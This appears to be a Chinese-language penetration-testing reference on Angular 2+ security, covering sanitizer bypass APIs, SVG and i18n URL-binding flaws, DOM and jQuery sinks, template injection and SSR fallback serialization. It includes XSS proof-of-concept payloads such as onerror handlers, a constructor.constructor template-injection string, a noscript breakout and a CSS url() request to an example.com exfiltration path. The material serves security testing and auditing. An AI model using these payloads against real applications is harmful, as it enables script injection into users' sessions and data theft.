---
attack_surface: [客户端利用, 注入类, 协议解析差异]
impact: [信息泄露, 身份伪造, 远程代码执行]
risk_level: 中
prerequisites:
  - Angular 2+ 与 TypeScript 基础（组件、模块、绑定、依赖注入）
  - 浏览器 DOM 与同源策略
  - XSS / 开放重定向 / CSRF 基础概念
related_techniques:
  - xss
  - csti-client-side-template-injection
  - ssti-server-side-template-injection
  - open-redirect
  - csrf
  - csp-bypass
  - sourcemap-leak
difficulty: 中级
tools:
  - browser-devtools
  - curl
  - burp-suite
---

# Angular — 模板净化绕过、SSR 信任边界与客户端 DOM sink

> 关联文档：[XSS](../../User%20input/Reflected%20Values/XSS/README.md) · [客户端模板注入 CSTI](../../User%20input/Reflected%20Values/Client%20Side%20Template%20Injection/README.md) · [SSTI](../../User%20input/Reflected%20Values/SSTI/README.md) · [开放重定向](../../User%20input/Reflected%20Values/Open%20Redirect/README.md) · [CSRF](../../User%20input/Forms-WebSockets-PostMsgs/Cross%20Site%20Request%20Forgery/README.md) · [CSP Bypass](../../User%20input/HTTP%20Headers/CSP%20Bypass/README.md)

---

# 0x01 原理与分类

## 1.0 TL;DR

Angular 是 Google 维护的开源客户端前端框架，使用 TypeScript 编写，模板默认按上下文编码或净化，并可通过 Angular Universal 做服务端渲染。典型攻击链是：先确认目标是 Angular 2+ 并读取 `main.js`、source map、路由表与 SSR 产物，再从 `bypassSecurityTrust*`、URL/HTML 绑定或运行时模板拼接处寻找净化缺口，随后在 DOM sink、SSR 回退元素或 transfer state 上落地 XSS、跨站请求或信息泄露。本文名词：`SecurityContext` 是净化绑定值时使用的安全上下文；`bypassSecurityTrust*` 是显式关闭净化并把值标记为可信的 API；SSR 指 Angular Universal 的服务端渲染，hydration 指浏览器接管服务端 HTML 的过程；transfer state 是服务端写入 `<script id="ng-state">` 的传输缓存；XSRF token 是 `HttpClient` 对同源变更请求附加的 `X-XSRF-TOKEN` 头。本文只讨论 Angular 2+；AngularJS 1.x 的表达式沙箱与模板注入不在范围内。

## 1.1 攻击面

| 攻击面 | 入口 | 成立条件 | 直接后果 |
|---|---|---|---|
| 净化 API 滥用 | `bypassSecurityTrust*` 配合 `[href]`、`[src]`、`[innerHTML]`、`[style]` | 应用把不可信输入传给这些方法 | XSS、任意资源加载、CSS 外带 |
| URL 绑定净化缺口 | SVG `<script>` 的 `href`/`xlink:href`；`i18n-*` 标记的 URL 属性 | 受影响版本 + 攻击者可控绑定 | XSS |
| HTML 绑定 | `innerHTML`、`outerHTML`、iframe `srcdoc` | 绑定值来自不可信输入且净化被绕过或存在解析差异 | HTML 注入、XSS |
| 模板表达式 | `{{}}`、运行时拼接的 `template` | 用户输入进入运行时编译的模板 | 代码执行 |
| SSR 回退序列化 | `<noscript>`、`<iframe>`、`<noembed>`、`<noframes>` 内的动态文本 | SSR + 能注入匹配闭合标签的内容 | XSS |
| SSR 请求源 | `Host`、`X-Forwarded-*` + 相对 `HttpClient` 请求 | SSR 渲染期发起相对请求且边缘代理不覆盖转发头 | 服务端请求导向、凭据外带 |
| Transfer state | `<script id="ng-state">` | SSR + 共享缓存或层级拦截器配置 | 跨账号信息泄露 |
| XSRF 令牌 | `HttpClient` 变更请求 + 攻击者可控 URL | CORS 预检允许攻击者 origin 与自定义头 | 令牌外泄、CSRF |
| Source map | `sourceMap` 配置、`[id].main.js`、`.map` 文件 | 生产环境部署了 map | 源码与接口泄露 |
| 客户端 DOM sink / 跳转 | `ElementRef`、`Renderer2`、`Document`、jQuery、`location` | 不可信输入到达 sink | XSS、开放重定向 |

## 1.2 分类依据

### 1.2.1 数据绑定与净化模型

绑定是组件与其对应视图之间的通信过程，用于在 Angular 框架中传递数据。数据可通过事件、插值、属性或双向绑定传递，也可通过 Service 在父子组件或无关联组件之间共享 [2] [22]。

Angular 的设计默认对所有数据进行编码或净化，使 XSS 的发现与利用更困难。数据处理有两条不同路径 [2]：

1. 插值或 `{{user_input}}`——执行上下文相关编码，把用户输入解释为文本。

   ```jsx
   //app.component.ts
   test = "<script>alert(1)</script><h1>test</h1>";

   //app.component.html
   {{test}}
   ```

   结果：`&lt;script&gt;alert(1)&lt;/script&gt;&lt;h1&gt;test&lt;/h1&gt;`

2. 绑定到属性、attribute、class 和 style，或 `[attribute]="user_input"`——按提供的安全上下文执行净化。

   ```jsx
   //app.component.ts
   test = "<script>alert(1)</script><h1>test</h1>";

   //app.component.html
   <div [innerHtml]="test"></div>
   ```

   结果：`<div><h1>test</h1></div>`

`SecurityContext` 共 6 种 [2] [10] [11]：

- `None`；
- `HTML`，当值按 HTML 解释时使用；
- `STYLE`，当把 CSS 绑定到 `style` 属性时使用；
- `URL`，用于 URL 属性，例如 `<a href>`；
- `SCRIPT`，用于 JavaScript 代码；
- `RESOURCE_URL`，用于会被加载并作为代码执行的 URL，例如 `<script src>`。

绑定可按数据流分类 [2]：

- 数据源到视图目标（包括*插值*、*属性*、*attribute*、*class* 和 *style*）；模板中用 `[]` 或 `{{}}`；
- 视图目标到数据源（包括*事件*）；模板中用 `()`；
- 双向；模板中用 `[()]`。

绑定可作用于属性、事件和 attribute，以及源指令的任意公开成员 [9]：

| 类型 | 目标 | 示例 |
| --- | --- | --- |
| Property | 元素属性、组件属性、指令属性 | `<img [alt]="hero.name" [src]="heroImageUrl">` |
| Event | 元素事件、组件事件、指令事件 | `<button type="button" (click)="onSave()">Save` |
| Two-way | 事件与属性 | `<input [(ngModel)]="name">` |
| Attribute | Attribute（例外） | `<button type="button" [attr.aria-label]="help">help` |
| Class | class 属性 | `<div [class.special]="isSpecial">Special` |
| Style | style 属性 | `<button type="button" [style.color]="isSpecial ? 'red' : 'green'">` |

### 1.2.2 按注入点与信任边界分类

Angular 的攻击面按注入点分为四组：

- **sink 类（0x03–0x04）**：应用主动关闭净化（`bypassSecurityTrust*`），或框架的 URL schema/`i18n-` 标记存在缺口，最终把攻击者数据送进 `[href]`、`[src]`、`[innerHTML]`、`[style]` 或直接 DOM 操作。核心问题是「数据到达了不编码的 sink」。
- **渲染阶段（0x05–0x06）**：模板表达式在浏览器（CSR）或 Angular Universal（SSR）被求值。CSR 需要用户输入进入运行时编译的模板；SSR 还额外暴露回退元素序列化、转发头导向请求源与 transfer state 三类信任边界。
- **令牌与逻辑（0x07–0x08）**：XSRF 令牌的附加规则与浏览器 URL 解析不一致，导致令牌被发往攻击者源；开放重定向来自应用直接把可控值交给 `location`、`Document.location`、`Location` 或 `Router`。
- **构建配置（0x09）**：生产环境暴露 source map，使 TypeScript 源码、接口路径与内部注释可被还原。

Angular 是客户端框架，不提供服务端保护；同一功能在浏览器端看似受控，直接请求服务端 API 仍可能绕过校验 [5]。模板净化能降低常见客户端 XSS，但开放重定向属于应用逻辑问题，仍需按 0x08 单独审查 [4]。SSR 部署同时存在客户端与服务端两条信任边界，需要分别审查 [2]。

---

# 0x02 检测 / 前置条件

## 2.1 侦察与指纹

### 2.1.1 识别 Angular 与构建产物

Angular 应用会把编译后的 JavaScript 放在浏览器开发者工具 Sources（或 Debugger）中，常见文件名是 `[id].main.js`，文件末尾可能带 `//# sourceMappingURL=[id].main.js.map` [2]。组件渲染出的 DOM 上常见 `_ngcontent-*` 属性（例如 `_ngcontent-pqg-c12`）；SSR 页面可能包含 `<script id="ng-state">`。先区分 Angular 2+ 与 AngularJS 1.x：两者模板语法与净化模型不同，本文的 payload 与结论不适用于 AngularJS 1.x。

### 2.1.2 工程结构与路由表

典型 NgModule 工程结构如下 [2]（standalone 工程默认无 `app.module.ts`/`app-routing.module.ts`，入口为 `app.config.ts` 的 `bootstrapApplication`）：

```bash
my-workspace/
├── ... #workspace-wide configuration files
├── src
│   ├── app
│   │   ├── app.module.ts #defines the root module, that tells Angular how to assemble the application
│   │   ├── app.component.ts #defines the logic for the application's root component
│   │   ├── app.component.html #defines the HTML template associated with the root component
│   │   ├── app.component.css #defines the base CSS stylesheet for the root component
│   │   ├── app.component.spec.ts #defines a unit test for the root component
│   │   └── app-routing.module.ts #provides routing capability for the application
│   ├── lib
│   │   └── src #library-specific configuration files
│   ├── index.html #main HTML page, where the component will be rendered in
│   └── ... #application-specific configuration files
├── angular.json #provides workspace-wide and project-specific configuration defaults
└── tsconfig.json #provides the base TypeScript configuration for projects in the workspace
```

每个 Angular 应用至少有一个根组件（`AppComponent`），它把组件层级与 DOM 连接起来。组件类包含应用数据与逻辑，并关联一个 HTML 模板；`@Component()` 装饰器标识其下方的类为组件，并提供模板及组件专属元数据。`AppComponent` 定义在 `app.component.ts` 中。

Angular NgModule 为一组组件声明编译上下文；采用 NgModule 的工程有根模块 `AppModule`，提供启动机制，通常还包含多个功能模块，定义在 `app.module.ts` 中。Angular 17+ 的新建工程默认使用 standalone 启动（`bootstrapApplication`），不再生成根 NgModule `AppModule`；standalone 工程仍可导入 NgModule，但入口是 `app.config.ts` 的 providers，并用 `provideRouter` 等 `provide*` 函数配置依赖。测试时要同时识别这两种结构。

`Router` NgModule 提供定义应用状态间导航路径的服务；NgModule 工程在 `app-routing.module.ts` 中配置 `RouterModule`，standalone 工程则在 `bootstrapApplication` 的 providers 中用 `provideRouter` 注册路由。

不绑定具体视图、需要跨组件共享的数据或逻辑放入服务类；服务类定义前使用 `@Injectable()` 装饰器，依赖注入（DI）让组件保持精简 [2] [7]。

测试时应优先读取 `app-routing.module.ts` 的路由表与 `angular.json`/`tsconfig.json` 的构建配置：路由表决定可达页面，构建配置决定 source map 与产物路径 [6] [8]。

### 2.1.3 安全检查清单

清单出自 [5]，可作为审查基线：

- [ ] Angular 被视为客户端框架，不期望它提供服务端保护（服务端仍需独立校验）
- [ ] 项目配置中脚本的 source map 已禁用（见 0x09）
- [ ] 不可信用户输入在用于模板前始终经过插值或净化
- [ ] 用户无法控制服务端或客户端模板（见 0x05）
- [ ] 不可信用户输入在应用信任前，按适当的安全上下文净化（见 0x03）
  - [ ] `BypassSecurity*` 方法不用于不可信输入（见 3.1）
- [ ] 不可信用户输入不传给 `ElementRef`、`Renderer2`、`Document` 等 Angular 类，也不传给 jQuery/DOM sink（见 4.3–4.4）

每一项的验证方法与失败信号见 A.1。

## 2.2 前置条件与限制

| 前提 | 说明 |
|---|---|
| 客户端框架边界 | Angular 的校验与净化只在浏览器侧生效；直接调用服务端 API、重放请求或在浏览器外构造请求可绕过前端控制 [5] |
| 默认净化 | 插值与上下文净化默认开启；只有绕过净化、使用错误上下文或把数据交给非 Angular sink 时才形成 XSS |
| 模板控制权 | 模板注入需要用户输入进入运行时编译的模板；普通插值把输入当数据，不会二次编译（见 5.1） |
| SSR 条件 | 0x06 的三类问题分别要求 SSR 渲染、相对服务端请求、共享缓存或层级拦截器等具体部署条件 |
| 受影响版本 | 公告类条目（3.2、3.3、6.1、6.2、6.3、7）的受影响/修复版本已按 GHSA 公告补入各小节：3.2.3（[24]）、3.3.3（[25]）、6.1.3（[26]）、6.2.3（[27][28]）、6.3.3（[29]）、7.1.3（[30]） |
| 框架范围 | 本文只覆盖 Angular 2+；AngularJS 1.x 的模板表达式沙箱与 CSP 绕过属于另一套机制 |

---

# 0x03 净化绕过：BypassSecurity* 与 URL 绑定缺口

Angular 的净化可按上下文关闭或绕过。一类是应用主动调用 `bypassSecurityTrust*`；另一类是受影响版本的编译器 schema 或翻译属性没有把某些 URL 当作可执行资源。两者最终都把攻击者可控值送进 `[href]`、`[src]`、`[innerHTML]`、`[style]` 等绑定。

## 3.1 Bypass Security Trust 方法

### 3.1.1 机制

Angular 提供一组方法，绕过默认净化并把某个值标记为在特定上下文中可信。`sanitize()` 按传入的 `SecurityContext` 清洗数据，但上下文必须与数据的实际用途一致；例如用 `SecurityContext.URL` 清洗 HTML 内容，不能防御危险的 HTML 值，错误的安全上下文可导致 XSS [3] [10]。

### 3.1.2 怎么用

以下五个示例分别对应 URL、资源 URL、HTML、脚本与样式上下文 [3]。

1. `bypassSecurityTrustUrl` 把给定值标记为可信 URL：

   ```jsx
   //app.component.ts
   this.trustedUrl = this.sanitizer.bypassSecurityTrustUrl('javascript:alert()');

   //app.component.html
   <a class="e2e-trusted-url" [href]="trustedUrl">Click me</a>

   //result
   <a _ngcontent-pqg-c12="" class="e2e-trusted-url" href="javascript:alert()">Click me</a>
   ```

2. `bypassSecurityTrustResourceUrl` 用于表示给定值是安全的资源 URL：

   ```jsx
   //app.component.ts
   this.trustedResourceUrl = this.sanitizer.bypassSecurityTrustResourceUrl("https://www.google.com/images/branding/googlelogo/1x/googlelogo_light_color_272x92dp.png");

   //app.component.html
   <iframe [src]="trustedResourceUrl"></iframe>

   //result
   <iframe _ngcontent-nre-c12="" src="https://www.google.com/images/branding/googlelogo/1x/googlelogo_light_color_272x92dp.png"></iframe>
   ```

3. `bypassSecurityTrustHtml` 用于表示给定值是安全 HTML。注意：以这种方式把 `script` 元素插入 DOM 树不会执行其中的 JavaScript，取决于这些元素被加入 DOM 树的方式。

   ```jsx
   //app.component.ts
   this.trustedHtml = this.sanitizer.bypassSecurityTrustHtml("<h1>html tag</h1><svg onclick=\"alert('bypassSecurityTrustHtml')\" style=display:block>blah</svg>");

   //app.component.html
   <p style="border:solid" [innerHtml]="trustedHtml"></p>

   //result
   <h1>html tag</h1>
   <svg onclick="alert('bypassSecurityTrustHtml')" style="display:block">blah</svg>
   ```

4. `bypassSecurityTrustScript` 把给定值标记为可信 JavaScript。它不会让通过 `innerHTML` 插入的 `<script>` 元素执行；浏览器插入 DOM 的语义仍然生效。

   ```jsx
   //app.component.ts
   this.trustedScript = this.sanitizer.bypassSecurityTrustScript("alert('bypass Security TrustScript')");

   //app.component.html
   <script [innerHtml]="trustedScript"></script>

   //result
   -
   ```

5. `bypassSecurityTrustStyle` 用于表示给定值是安全 CSS。以下示例演示 CSS 注入：

   ```jsx
   //app.component.ts
   this.trustedStyle = this.sanitizer.bypassSecurityTrustStyle('background-image: url(https://example.com/exfil/a)');

   //app.component.html
   <input type="password" name="pwd" value="01234" [style]="trustedStyle">

   //result
   Request URL: GET example.com/exfil/a
   ```

### 3.1.3 条件与失败场景

- `bypassSecurityTrustUrl` 只有把 `javascript:` 值放进可执行 URL 属性的绑定（如 `<a [href]>`）并在用户点击时才会执行；普通文本展示不会触发。
- `bypassSecurityTrustResourceUrl` 需要目标属性是资源加载上下文（如 iframe `[src]`）；值被标记为可信后，浏览器会按该 URL 加载资源。
- `bypassSecurityTrustHtml` 中，`<script>` 标签经 `innerHTML` 插入后不执行，但 `svg onclick` 等事件处理器会保留在结果中，可在用户交互时执行；示例结果保留了 `onclick` 与 `<h1>`。
- `bypassSecurityTrustScript` 的示例结果为 `-`：通过 `innerHTML` 插入的脚本不执行，该方法不能直接让模板中的脚本运行。
- `bypassSecurityTrustStyle` 可让 CSS 的 `url()` 向外部主机发起请求；示例中密码输入框的样式绑定触发了对 `example.com/exfil/a` 的 GET 请求。
- 使用 `sanitize()` 时，安全上下文与数据用途不匹配会失效：`SecurityContext.URL` 不能清洗 HTML，`SecurityContext.HTML` 也不能替代 URL 校验。

## 3.2 SVG 脚本的 URL 绑定

### 3.2.1 机制

审查模板或 source map 时，注意 SVG `<script>` 元素的 `href` 或 `xlink:href` 是否绑定了用户可控数据。旧版 Angular 编译器的净化 schema 没有把这些 attribute 归类为可执行资源 URL，导致 URL 净化被跳过 [24]。

### 3.2.2 怎么用

用受控的外部脚本 URL 或 `data:text/javascript,alert(1)` 进行测试，确认浏览器是否加载或执行该脚本。普通 HTML `<a href>` 不是同一个 sink；需要的是 SVG `<script>` 的 `href`/`xlink:href` 绑定。

### 3.2.3 条件与失败场景

- 需要模板中存在 SVG `<script>`，且其 `href`/`xlink:href` 绑定攻击者可控值。
- 需要受影响版本（`@angular/compiler`、`@angular/core`）：`>=21.1.0-next.0 <21.1.0-rc.0`、`>=21.0.0-next.0 <21.0.7`、`>=20.0.0-next.0 <20.3.16`、`>=19.0.0-next.0 <19.2.18`、`<=18.2.14`；修复版本 `21.1.0-rc.0`、`21.0.7`、`20.3.16`、`19.2.18`，`<=18.2.14` 无修复（GHSA-jrmj-c5cx-3cw6，CVE-2026-22610）[24]。
- 若浏览器不把目标 URL 当作脚本加载（MIME、CSP 或解析行为限制），则利用不成立。

## 3.3 i18n 翻译属性

### 3.3.1 机制

搜索带 URL 的属性上的 `i18n-href`、`i18n-action`、`i18n-formaction`、`i18n-src` 以及其他 `i18n-` 标记。在受影响的 Angular 构建中，把这类属性标记为待翻译，可能使其绕过 URL 净化，即使插值本身来自不可信输入 [25]。

### 3.3.2 怎么用

通过应用的 URL 输入字段提交 `javascript:alert(1)`，在点击或提交前检查生成的 attribute 值，确认净化是否被跳过。

### 3.3.3 条件与失败场景

- 需要同时具备 `i18n-<attribute>` 标记和攻击者可控的绑定；普通的翻译标签不满足条件。
- 需要受影响构建（`@angular/compiler`、`@angular/core`）：`>=22.0.0-next.0 <22.0.0-next.3`、`>=21.0.0-next.0 <21.2.4`、`>=20.0.0-next.0 <20.3.18`、`>=19.0.0-next.0 <19.2.20`、`>=17.0.0-next.0 <=18.2.14`；修复版本 `22.0.0-next.3`、`21.2.4`、`20.3.18`、`19.2.20`，`17.0.0-next.0` 至 `18.2.14` 无修复（GHSA-g93w-mfhg-p222，CVE-2026-32635）[25]。
- 若应用对 URL 做二次白名单校验，或浏览器不执行该 scheme，则利用失败。

---

# 0x04 HTML 注入与 XSS sink

HTML 绑定与直接 DOM 操作是 Angular 应用最常见的 XSS 落点，属于 [XSS](../../User%20input/Reflected%20Values/XSS/README.md) 的 sink 视角。Angular 只对经过模板绑定的值做净化；`ElementRef`、`Renderer2`、`Document` 与 jQuery 属于绕过模板层、直接操作 DOM 的 sink。

## 4.1 HTML 绑定（innerHTML / outerHTML / srcdoc）

### 4.1.1 机制

当用户输入绑定到 `innerHTML`、`outerHTML` 或 iframe 的 `srcdoc` 时，Angular 把值按 HTML 解释，并使用 `SecurityContext.HTML` 净化。良性的 HTML 注入可能仍然可见，而已知的可执行结构会被移除；当净化被绕过、使用了不安全的 sink，或发现净化器与浏览器解析差异时，才成为 XSS [3]。

### 4.1.2 怎么用

`innerHTML` 示例：

```jsx
//app.component.ts
import { Component} from '@angular/core';

@Component({
  selector: 'app-root',
  templateUrl: './app.component.html'
})
export class AppComponent{
	//define a variable with user input
  test = "<script>alert(1)</script><h1>test</h1>";
}

//app.component.html
<div [innerHTML]="test"></div>
```

结果为 `<div><h1>test</h1></div>`。

### 4.1.3 条件与失败场景

- 需要不可信值绑定到 `innerHTML`、`outerHTML` 或 iframe `srcdoc`；绑定到文本插值不会进入 HTML 解析。
- Angular 的 HTML 净化会移除 `<script>` 等可执行结构；示例中 `<script>` 被去掉，仅保留 `<h1>`。
- `outerHTML` 会替换元素自身并影响父级解析，`srcdoc` 写入的是 iframe 文档；两者同属 HTML 上下文，但可利用性取决于浏览器解析与净化差异。
- 要达成 XSS，还需净化绕过（0x03）、不安全 sink，或 `mXSS` 式的解析差异；仅 HTML 注入本身不等于 XSS。

## 4.2 DOM 接口（document.write / createElement）

### 4.2.1 机制

可以直接使用 Document 接口访问 DOM。若用户输入未经校验就进入这些调用，会导致跨站脚本（XSS）[23]。以下示例使用 `document.write()` 与 `document.createElement()` [4] [12]。

### 4.2.2 怎么用

```jsx
//app.component.ts 1
import { Component} from '@angular/core';

@Component({
  selector: 'app-root',
  template: ''
})
export class AppComponent{
  constructor () {
    document.open();
    document.write("<script>alert(document.domain)</script>");
    document.close();
  }
}

//app.component.ts 2
import { Component} from '@angular/core';

@Component({
  selector: 'app-root',
  template: ''
})
export class AppComponent{
  constructor () {
    var d = document.createElement('script');
    var y = document.createTextNode("alert(1)");
    d.appendChild(y);
    document.body.appendChild(d);
  }
}

//app.component.ts 3
import { Component} from '@angular/core';

@Component({
  selector: 'app-root',
  template: ''
})
export class AppComponent{
  constructor () {
	var a = document.createElement('img');
	a.src='1';
	a.setAttribute('onerror','alert(1)');
	document.body.appendChild(a);
  }
}
```

### 4.2.3 条件与失败场景

- 需要不可信输入到达 `document.write()`、`createElement()` + `appendChild()` 或 `setAttribute('onerror', ...)` 的调用链；示例把 payload 写死在代码里，真实场景要找用户输入的流入点。
- 这些调用直接操作 DOM，不经过 Angular 模板净化；即使模板本身安全，组件构造函数中的直接 DOM 操作仍可执行脚本。
- `<img src=1 onerror=...>` 依赖图片加载失败触发事件；`document.write` 的脚本依赖文档解析阶段执行。

## 4.3 Angular 类（ElementRef / Renderer2）

### 4.3.1 机制

Angular 中用于操作 DOM 元素的类包括 `ElementRef`、`Renderer2`、`Location` 和 `Document`；后两者的开放重定向用法见 0x08。`Renderer2` 在 DOM 元素与组件代码之间提供抽象层，`ElementRef` 只持有元素引用；按 Angular 文档，`ElementRef` 应仅在必须直接访问 DOM 时作为最后手段使用 [4] [14] [15] [16]。

`ElementRef` 的 `nativeElement` 属性可直接操作 DOM，使用不当会造成 XSS。`Renderer2` 的 `setAttribute()` 没有 XSS 防护；`setProperty()` 可设置 `innerHTML` 并触发 XSS。研究还检查了 `setStyle()`、`createComment()` 和 `setValue()` 与 XSS/CSS 注入的关系，因功能限制未发现有效攻击向量。

### 4.3.2 怎么用

`ElementRef.nativeElement` 示例 [4]：

```tsx
//app.component.ts
import { Component, ElementRef, ViewChild, AfterViewInit } from '@angular/core';

@Component({
  selector: 'app-root',
  templateUrl: './app.component.html',
  styleUrls: ['./app.component.css']
})
export class AppComponent {
...
  constructor(private elementRef: ElementRef) {
    const s = document.createElement('script');
    s.type = 'text/javascript';
    s.textContent = 'alert("Hello World")';
    this.elementRef.nativeElement.appendChild(s);
 }
}
```

`Renderer2.setAttribute()` 示例 [4]：

```tsx
//app.component.ts
import {Component, Renderer2, ElementRef, ViewChild, AfterViewInit } from '@angular/core';

@Component({
  selector: 'app-root',
  templateUrl: './app.component.html',
  styleUrls: ['./app.component.css']
})
export class AppComponent {
  
  public constructor (
    private renderer2: Renderer2
  ){}
  @ViewChild("img") img!: ElementRef;

  setAttribute(){
    this.renderer2.setAttribute(this.img.nativeElement, 'src', '1');
    this.renderer2.setAttribute(this.img.nativeElement, 'onerror', 'alert(1)');
 }
}

//app.component.html
<img #img>
<button (click)="setAttribute()">Click me!</button>
```

`Renderer2.setProperty()` 示例 [4]：

```tsx
//app.component.ts
import {Component, Renderer2, ElementRef, ViewChild, AfterViewInit } from '@angular/core';

@Component({
  selector: 'app-root',
  templateUrl: './app.component.html',
  styleUrls: ['./app.component.css']
})
export class AppComponent {

  public constructor (
    private renderer2: Renderer2
  ){}
  @ViewChild("img") img!: ElementRef;

  setProperty(){
    this.renderer2.setProperty(this.img.nativeElement, 'innerHTML', '<img src=1 onerror=alert(1)>');
 }
}

//app.component.html
<img #img>
<button (click)="setProperty()">Click me!</button>
```

（原示例模板为 `<a #a>`，与 `@ViewChild("img")` 的选择器不一致，此处统一为 `<img #img>`。）

### 4.3.3 条件与失败场景

- 需要不可信输入到达 `nativeElement.appendChild()`、`setAttribute()` 或 `setProperty()`；示例中的 payload 是固定值，真实测试要确认输入流。
- `ElementRef` 示例通过 `document.createElement('script')` 创建脚本元素，再追加到 `nativeElement`；脚本元素以这种方式插入会执行。
- `setAttribute('onerror', ...)` 需要目标元素（示例为 `<img src=1>`）加载失败后触发事件；`setProperty('innerHTML', '<img src=1 onerror=alert(1)>')` 需要目标元素允许设置 `innerHTML`。
- `setStyle()`、`createComment()`、`setValue()` 未发现有效 XSS/CSS 注入向量，受其功能限制。

## 4.4 jQuery（html / parseHTML）

### 4.4.1 机制

jQuery 可与 Angular 一起使用来操作 DOM。接受 HTML 字符串的方法在传入不可信输入时可能引入 XSS；在同时依赖 jQuery 的 Angular 工程中，以下模式仍然适用 [4]。

`html()` 方法获取匹配元素集合中第一个元素的 HTML 内容，或设置每个匹配元素的 HTML 内容。按设计，任何接受 HTML 字符串的 jQuery 构造器或方法都可能执行代码，方式包括注入 `<script>` 标签或使用会执行代码的 HTML attribute [4]。

`jQuery.parseHTML()` 使用原生方法把字符串转换为 DOM 节点集合，然后可插入文档。大多数接受 HTML 字符串的 jQuery API 会运行其中的脚本；`parseHTML()` 默认不运行解析出的脚本，除非 `keepScripts` 显式为 `true`，但在多数环境中仍可通过 `<img onerror>` 等 attribute 间接执行 [4] [17]。

### 4.4.2 怎么用

`html()` 示例 [4]：

```tsx
//app.component.ts
import { Component, OnInit } from '@angular/core';
import * as $ from 'jquery';

@Component({
  selector: 'app-root',
  templateUrl: './app.component.html',
  styleUrls: ['./app.component.css']
})
export class AppComponent implements OnInit 
{
  ngOnInit() 
  {
    $("button").on("click", function()
    {
      $("p").html("<script>alert(1)</script>");
    });
  }
}

//app.component.html
<button>Click me</button>
<p>some text here</p>
```

`jQuery.parseHTML()` 签名 [17]：

```tsx
jQuery.parseHTML(data [, context ] [, keepScripts ])
```

`jQuery.parseHTML()` 示例 [4]：

```tsx
//app.component.ts
import { Component, OnInit } from '@angular/core';
import * as $ from 'jquery';

@Component({
  selector: 'app-root',
  templateUrl: './app.component.html',
  styleUrls: ['./app.component.css']
})
export class AppComponent implements OnInit 
{
  ngOnInit() 
  {
    $("button").on("click", function()
    {
      var $palias = $("#palias"),
        str = "<img src=1 onerror=alert(1)>",
        html = $.parseHTML(str),
        nodeNames = [];
      $palias.append(html);
    });
  }
}

//app.component.html
<button>Click me</button>
<p id="palias">some text</p>
```

### 4.4.3 条件与失败场景

- 需要工程引入 jQuery，且不可信输入到达 `html()`、接受 HTML 字符串的构造器或 `parseHTML()` 之后的插入点。
- `html()` 按设计执行传入 HTML 中的脚本；`parseHTML()` 默认 `keepScripts` 为 false，不直接执行 `<script>`，但 `<img src=1 onerror=...>` 在插入后仍可触发。
- Angular 的模板净化不覆盖 jQuery 的调用；即使绑定层做了净化，jQuery sink 仍需单独审查。

---

# 0x05 模板注入（CSR / SSR）

模板注入发生在用户输入被当作 Angular 模板语法求值，而不是被当作数据插值。浏览器端模板表达式求值属于 [客户端模板注入 CSTI](../../User%20input/Reflected%20Values/Client%20Side%20Template%20Injection/README.md) 的研究范围；服务端模板注入的通用方法见 [SSTI](../../User%20input/Reflected%20Values/SSTI/README.md)。

## 5.1 Client-Side Rendering（CSR）

### 5.1.1 机制

Angular 使用模板动态构造页面，模板表达式放在双花括号 `{{}}` 中由框架求值；例如 `{{1+1}}` 会显示为 2。Angular 通常会转义可能被解释为标记或模板语法的用户输入（例如 `<`、`>`、`'`、`"`、`` ` `` 等字符），因此利用可能需要绕过这些限制，例如使用不依赖黑名单字符就能构造 JavaScript 字符串的函数。具体 payload 取决于可用的 Angular 上下文、属性和变量 [3]。

`constructor` 指对象的 `constructor` 属性；当攻击者输入被拼接进应用在运行时编译的模板时，可能实现任意代码执行。普通插值把同样的输入当作数据，不会把它编译成新模板 [3]。

### 5.1.2 怎么用

```jsx
//app.component.ts
const _userInput = '{{constructor.constructor(\'alert(1)\')()}}'
@Component({
	selector: 'app-root',
	template: '<h1>title</h1>' + _userInput
})
```

源文括号不闭合，此处按语法补全。

### 5.1.3 条件与失败场景

- 需要用户输入被拼接到运行时编译的模板中（例如 JIT 或动态组件路径）；模板在构建期固定、输入只走插值时，不会触发。
- 需要绕过 Angular 对 `<`、`>`、`'`、`"`、`` ` `` 等字符的转义；payload 形式取决于模板上下文、可访问的属性与变量。
- 普通插值 `{{user_input}}` 把输入当数据，不会二次编译；不能把模板注入与普通 XSS 混为一谈。

## 5.2 Server-Side Rendering（SSR）

### 5.2.1 机制

与在浏览器 DOM 中执行的 CSR 不同，Angular Universal 负责模板文件的服务端渲染，再把结果发送给用户。尽管渲染位置不同，Angular Universal 沿用 CSR 的净化机制；SSR 中的模板注入可用与 CSR 相同的方式识别，因为使用的模板语言相同。使用 Pug、Handlebars 等第三方模板引擎时，也可能引入新的模板注入漏洞 [3] [13]。

### 5.2.2 怎么用

SSR 模板注入的识别与 CSR 相同：检查模板表达式是否拼接了用户输入，并确认该模板是否在服务端编译。若工程接入 Pug、Handlebars 等第三方模板引擎，需要审查对应模板文件与渲染调用；服务端模板注入的通用 payload 与判据见 [SSTI](../../User%20input/Reflected%20Values/SSTI/README.md)。

### 5.2.3 条件与失败场景

- 需要 SSR 部署，且用户输入进入 Angular 模板或第三方模板引擎的模板。
- Angular Universal 沿用 CSR 的净化；普通插值不构成模板注入，仍需运行时编译或第三方引擎求值。
- 第三方模板引擎会扩大攻击面，但需要确认其确实参与渲染，且模板内容受用户影响；版本差异需按所用引擎单独确认 [3]。

---

# 0x06 SSR 特有攻击面

以下三类问题只在 SSR 部署成立，分别对应序列化、请求源与缓存。

## 6.1 Fallback 原始内容序列化

### 6.1.1 机制

Angular SSR 的 DOM 模拟在序列化 `<noscript>`、`<iframe>`、`<noembed>` 和 `<noframes>` 内的动态文本时，没有转义匹配的闭合标签。若攻击者文本被绑定在这些元素内，浏览器会把注入元素解析到 fallback 元素之外，即使 Angular 的客户端插值本身是安全的。该路径依赖 SSR 与具体 fallback 元素；公告还指出 critical CSS 内联可能导致第二次解析/序列化 [26]。

### 6.1.2 怎么用

在其中一个 fallback 元素内绑定攻击者文本，尝试匹配的闭合标签加上无害的执行标记，例如：

```text
</noscript><img src=x onerror=alert(1)>
```

对比**原始 HTTP 响应**与水合后的 DOM：关键结果是浏览器把注入元素解析到 fallback 元素之外。仅看水合后的 DOM 或仅看页面 HTML 变化不足以确认。

### 6.1.3 条件与失败场景

- 需要 SSR，且攻击者文本绑定在 `<noscript>`、`<iframe>`、`<noembed>` 或 `<noframes>` 内的动态文本位置。
- 需要匹配具体 fallback 元素的闭合标签；不同元素与浏览器解析行为决定 payload 是否生效。
